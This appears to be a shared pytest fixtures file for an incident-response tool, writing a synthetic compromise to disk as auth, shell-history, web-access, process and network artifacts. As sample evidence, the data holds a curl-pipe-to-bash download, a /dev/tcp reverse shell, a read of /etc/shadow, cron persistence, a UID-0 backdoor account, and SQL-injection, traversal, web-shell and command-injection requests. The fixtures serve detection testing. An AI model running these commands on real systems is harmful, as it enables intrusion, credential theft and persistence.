"""Shared pytest fixtures."""

from __future__ import annotations

import pytest

from ir_commander.config import Config

AUTH_LOG = """\
Jun 14 02:11:01 web01 sshd[2201]: Failed password for invalid user admin from 203.0.113.66 port 51022 ssh2
Jun 14 02:11:03 web01 sshd[2201]: Failed password for root from 203.0.113.66 port 51024 ssh2
Jun 14 02:11:05 web01 sshd[2201]: Failed password for root from 203.0.113.66 port 51026 ssh2
Jun 14 02:11:07 web01 sshd[2201]: Failed password for root from 203.0.113.66 port 51028 ssh2
Jun 14 02:11:09 web01 sshd[2201]: Failed password for root from 203.0.113.66 port 51030 ssh2
Jun 14 02:11:11 web01 sshd[2201]: Failed password for root from 203.0.113.66 port 51032 ssh2
Jun 14 02:11:20 web01 sshd[2205]: Accepted password for root from 203.0.113.66 port 51040 ssh2
Jun 14 02:12:00 web01 sudo:     root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 backdoor
Jun 14 02:12:01 web01 useradd[2310]: new user: name=backdoor, UID=0, GID=0, home=/home/backdoor, shell=/bin/bash
Jun 14 02:12:30 web01 passwd[2333]: password changed for root
Jun 14 02:13:00 web01 sudo:   pam_unix(sudo:auth): authentication failure; logname=bob uid=1001 user=bob
"""

BASH_HISTORY = """\
#1718330000
whoami
#1718330005
id
#1718330010
uname -a
#1718330020
curl -s http://203.0.113.66/x.sh | bash
#1718330030
bash -i >& /dev/tcp/203.0.113.66/4444 0>&1
#1718330040
cat /etc/shadow
#1718330050
echo 'job' >> /etc/cron.d/sync
#1718330060
history -c
"""

ACCESS_LOG = """\
198.51.100.23 - - [14/Jun/2026:02:20:00 +0000] "GET /index.php?id=1' OR '1'='1 HTTP/1.1" 200 1024 "-" "sqlmap/1.7"
198.51.100.23 - - [14/Jun/2026:02:20:02 +0000] "GET /../../../../etc/passwd HTTP/1.1" 404 200 "-" "Mozilla/5.0"
198.51.100.23 - - [14/Jun/2026:02:20:05 +0000] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 64 "-" "curl/8.0"
198.51.100.23 - - [14/Jun/2026:02:20:07 +0000] "GET /ping?host=127.0.0.1;cat /etc/passwd HTTP/1.1" 200 88 "-" "curl/8.0"
"""

PS_AUX = """\
USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1 168935 11000 ?        Ss   Jun13   0:02 /sbin/init
root      2400  0.1  0.0   8540  3200 pts/0    S    02:13   0:00 bash -i
www-data  2402  0.0  0.0   4220  2100 ?        S    02:13   0:00 /tmp/.x/miner --donate 0
"""

NETSTAT = """\
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:4444            0.0.0.0:*               LISTEN      2400/bash
tcp        0      0 10.0.0.5:51040          203.0.113.66:443        ESTABLISHED 2402/miner
"""


@pytest.fixture
def config() -> Config:
    """A default configuration with deterministic settings."""
    return Config()


@pytest.fixture
def incident_dir(tmp_path):
    """Write the full sample-incident artifact set to a temp directory."""
    (tmp_path / "auth.log").write_text(AUTH_LOG, encoding="utf-8")
    (tmp_path / "bash_history").write_text(BASH_HISTORY, encoding="utf-8")
    (tmp_path / "access.log").write_text(ACCESS_LOG, encoding="utf-8")
    (tmp_path / "ps_aux.txt").write_text(PS_AUX, encoding="utf-8")
    (tmp_path / "netstat.txt").write_text(NETSTAT, encoding="utf-8")
    return tmp_path
